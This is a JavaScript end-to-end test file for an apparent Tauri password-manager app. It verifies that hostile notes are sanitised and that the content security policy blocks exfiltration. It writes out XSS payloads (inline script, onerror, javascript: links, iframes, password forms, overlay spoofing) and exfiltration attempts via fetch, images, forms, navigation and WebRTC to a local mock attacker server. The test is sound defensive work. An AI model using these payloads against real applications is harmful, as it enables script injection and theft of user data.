/*
MIT License

Copyright (c) 2026 Petteri Kautonen

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
*/
// Hostile notes. A note may be written by someone else, so it must not be able to do anything but show text.

import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { once } from "node:events";
import { createServer } from "node:http";
import { createServer as createTcpServer } from "node:net";
import { createUsers } from "./support/app.mjs";
import { sleep, waitFor } from "./support/processes.mjs";
import { scenario } from "./support/scenario.mjs";

const note = ".EntryNotesEditor-TextArea";
const editor = ".jodit-wysiwyg";
const pixel =
    "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

/** Every request to the server of the attacker. */
const requests = [];
const attacker = createServer((request, response) => {
    requests.push(request.url);
    // Nothing is answered to a download, so that it leaves no file
    if (request.url === "/download") {
        response.destroy();
        return;
    }
    response.end("attacker");
});
let address;
let app;

const createNote = () =>
    [
        "<style>body { display: none }</style>",
        '<div class="ant-modal-mask" id="root" style="position:fixed;inset:0;z-index:9999;color:green">cover</div>',
        `<form action="${address}/form"><input type="password" value="x"><button>Send</button></form>`,
        `<img src="${address}/image" alt="remote"><img src="${pixel}" alt="own">`,
        `<p style="background-image:url(${address}/css);text-align:center">center</p>`,
        `<a href="${address}/link">web link</a> <a href="javascript:window.isHarmed=true">script link</a>`,
        `<iframe src="${address}/frame"></iframe>`,
        '<script>window.isHarmed = true</script><img src="x" onerror="window.isHarmed = true">',
    ].join("\n");

const createMarkdown = () =>
    `# Title\n\n- [x] done\n\n**bold** [markdown link](${address}/markdown)\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n${createNote()}`;

const step = scenario(import.meta.url, async ({ app: started, server }) => {
    app = started;
    attacker.listen(0, "localhost").unref();
    await once(attacker, "listening");
    address = `http://localhost:${attacker.address().port}`;

    await createUsers(app, server, { maria: "manager" });
    const [directoryId] = await app.call("server_create_directory", { properties: '{"name":"Notes"}' });
    const toEntry = (name, notes, useMarkdown) => ({
        directoryId,
        revision: 0,
        content: JSON.stringify({ name, password: "example", notes, useMarkdown }),
    });
    const saved = [toEntry("Markdown", createMarkdown(), true), toEntry("HTML", createNote(), false)];
    await app.call("server_change_entries", { changes: { saved, deleted: [] } });
    await app.reload();
    await app.expand("Notes");
});

/** Checks what is left of the hostile note in an element. */
const checkIsClean = async selector => {
    const found = await app.run(name => {
        const element = appTest.find(name);
        const cover = [...element.querySelectorAll("*")].find(
            item => item.childElementCount === 0 && item.textContent === "cover"
        );
        const values = (query, attribute) =>
            [...element.querySelectorAll(query)].map(item => item.getAttribute(attribute));
        return {
            harmful: values(
                "style, form, button, iframe, script, [onerror], input:not([type=checkbox]:disabled)",
                "outerHTML"
            ).length,
            coverAttributes: ["class", "id", "style"].map(attribute => cover.getAttribute(attribute) ?? ""),
            images: values("img", "src").filter(Boolean),
            hasImage: [...element.querySelectorAll("img")].some(image => image.naturalWidth === 1),
            links: values("a", "href").filter(Boolean),
            backgrounds: [...element.querySelectorAll("*")].filter(item => item.style?.backgroundImage).length,
            isCentered: [...element.querySelectorAll("p")].some(item => item.style.textAlign === "center"),
            contain: getComputedStyle(element).contain,
            isHarmed: window.isHarmed ?? false,
        };
    }, selector);
    assert.equal(found.harmful, 0, "harmful elements");
    assert.ok(!found.coverAttributes.join().match(/ant-modal|root|position|z-index/), `${found.coverAttributes}`);
    assert.deepEqual(found.images, [pixel]);
    assert.ok(found.hasImage, "the image inside the note is displayed");
    assert.ok(found.links.includes(`${address}/link`));
    assert.ok(found.links.every(link => link.startsWith(address)));
    assert.equal(found.backgrounds, 0);
    assert.ok(found.isCentered, "harmless styles are kept");
    assert.equal(found.contain, "paint", "the note can't draw outside of its area");
    assert.equal(found.isHarmed, false);
};

/** Clicks a link of the note, and gets the addresses the app would have opened in the browser. */
const clickLink = async text => {
    await app.run(
        (selector, name) => {
            appTest.asked.length = 0;
            [...appTest.find(selector).querySelectorAll("a")].find(link => link.textContent === name).click();
        },
        note,
        text
    );
    await sleep(300);
    return await app.run(() =>
        appTest.asked.filter(({ command }) => command === "plugin:shell|open").map(({ args }) => args.path)
    );
};

step("a note in Markdown shows only the harmless parts", async () => {
    await app.select("Markdown");
    await app.wait("the note", selector => appTest.find(selector)?.querySelector("h1"), note);
    await sleep(500);
    await checkIsClean(note);
    const { bold, table, boxes } = await app.run(selector => {
        const count = query => appTest.find(selector).querySelectorAll(query).length;
        return { bold: count("strong"), table: count("table"), boxes: count("input[type=checkbox]") };
    }, note);
    assert.deepEqual([bold, table, boxes], [1, 1, 1]);
});

step("links open in the browser, and only those to the web", async () => {
    assert.deepEqual(await clickLink("markdown link"), [`${address}/markdown`]);
    assert.deepEqual(await clickLink("web link"), [`${address}/link`]);
    assert.deepEqual(await clickLink("script link"), []);
    assert.equal(await app.run(() => window.isHarmed ?? false), false);
    assert.ok((await app.list()).includes("Markdown"), "the app is still in the window");
});

step("a note in HTML shows only the harmless parts", async () => {
    const { revision } = await app.call("server_settings");
    const content = JSON.stringify({ fileOptions: { useHtmlOnNotes: true } });
    await app.call("server_save_settings", { revision, content });
    await app.reload();
    await app.expand("Notes");
    await app.select("HTML");
    await app.wait("the note", selector => appTest.find(selector)?.querySelector("a"), note);
    await sleep(500);
    await checkIsClean(note);
});

step("the HTML editor gets only the harmless parts", async () => {
    await app.menu("Items", "Edit");
    await app.wait("the editor", selector => appTest.find(selector)?.querySelector("a"), editor);
    await sleep(500);
    await checkIsClean(editor);
    await app.click("Cancel", ".ant-modal button");
    await app.waitForNoPopup();
});

step("the security policy had nothing to stop", async () => {
    // It is the second line of defence: the notes have been cleaned before it
    const { violations, parsed, isParsingReported } = await app.run(async () => {
        const violations = [...appTest.violations];
        const parsed = appTest.parsed.filter(html => html.includes("onerror=")).length;
        new DOMParser().parseFromString('<img alt="" onerror="void 0">', "text/html");
        await new Promise(resolve => setTimeout(resolve, 300));
        return { violations, parsed, isParsingReported: appTest.violations.length > violations.length };
    });
    assert.ok(parsed > 0, "the notes have been cleaned");
    // WebView2 158 also reports what is only parsed for cleaning, but 159 doesn't. One more would be from the page
    assert.deepEqual(
        // A library for the QR codes tries WebAssembly when the app starts, and does without it
        violations.filter(violation => violation !== "script-src wasm-eval"),
        Array(isParsingReported ? parsed : 0).fill("script-src-attr inline")
    );
});

step("the security policy stops what gets past the cleaning", async () => {
    await app.run(target => {
        new Image().src = `${target}/raw-image`;
        fetch(`${target}/raw-fetch`).catch(() => undefined);
        const form = document.createElement("form");
        form.action = `${target}/raw-form`;
        const script = document.createElement("script");
        script.textContent = "window.isHarmed = true";
        document.body.append(form, script);
        form.submit();
    }, address);
    await waitFor("the policy to stop them", async () => {
        const violations = (await app.run(() => appTest.violations)).join("\n");
        return ["img-src", "connect-src", "form-action", "script-src-elem inline"].every(name =>
            violations.includes(name)
        );
    });
    assert.equal(await app.run(() => window.isHarmed ?? false), false);
});

step("the attacker has got no requests", () => {
    assert.deepEqual(requests, []);
});

step("the window doesn't leave the app", async () => {
    await app.run(target => {
        location.href = `${target}/navigate`;
    }, address);
    await sleep(1000);
    assert.equal(await app.run(() => location.hostname), "tauri.localhost");
    assert.ok((await app.list()).includes("HTML"));
});

step("a script can't send anything out of the page", async () => {
    // The security policy doesn't cover these. The request of the previous step must not have been sent either
    const received = [];
    attacker.on("connection", () => received.push("connection"));
    const tcp = createTcpServer(socket => {
        received.push("WebRTC over TCP");
        socket.destroy();
    });
    tcp.listen(0, "127.0.0.1").unref();
    await once(tcp, "listening");
    const udp = createSocket("udp4", () => received.push("WebRTC over UDP"));
    udp.bind(0, "127.0.0.1").unref();
    await once(udp, "listening");

    await app.run(
        async (target, tcpPort, udpPort) => {
            const link = document.createElement("a");
            link.href = `${target}/download`;
            link.download = "download";
            const preconnect = document.createElement("link");
            preconnect.rel = "preconnect";
            preconnect.href = target;
            document.head.append(preconnect);
            document.body.append(link);
            link.click();

            const connection = new RTCPeerConnection({
                iceServers: [
                    { urls: `turn:127.0.0.1:${tcpPort}?transport=tcp`, username: "secret", credential: "x" },
                    { urls: `stun:127.0.0.1:${udpPort}` },
                ],
            });
            connection.createDataChannel("data");
            await connection.setLocalDescription(await connection.createOffer());
        },
        address,
        tcp.address().port,
        udp.address().port
    );
    await sleep(3000);
    tcp.close();
    udp.close();
    assert.deepEqual({ requests, received: [...new Set(received)] }, { requests: [], received: [] });
    assert.equal(await app.run(() => location.hostname), "tauri.localhost");
});
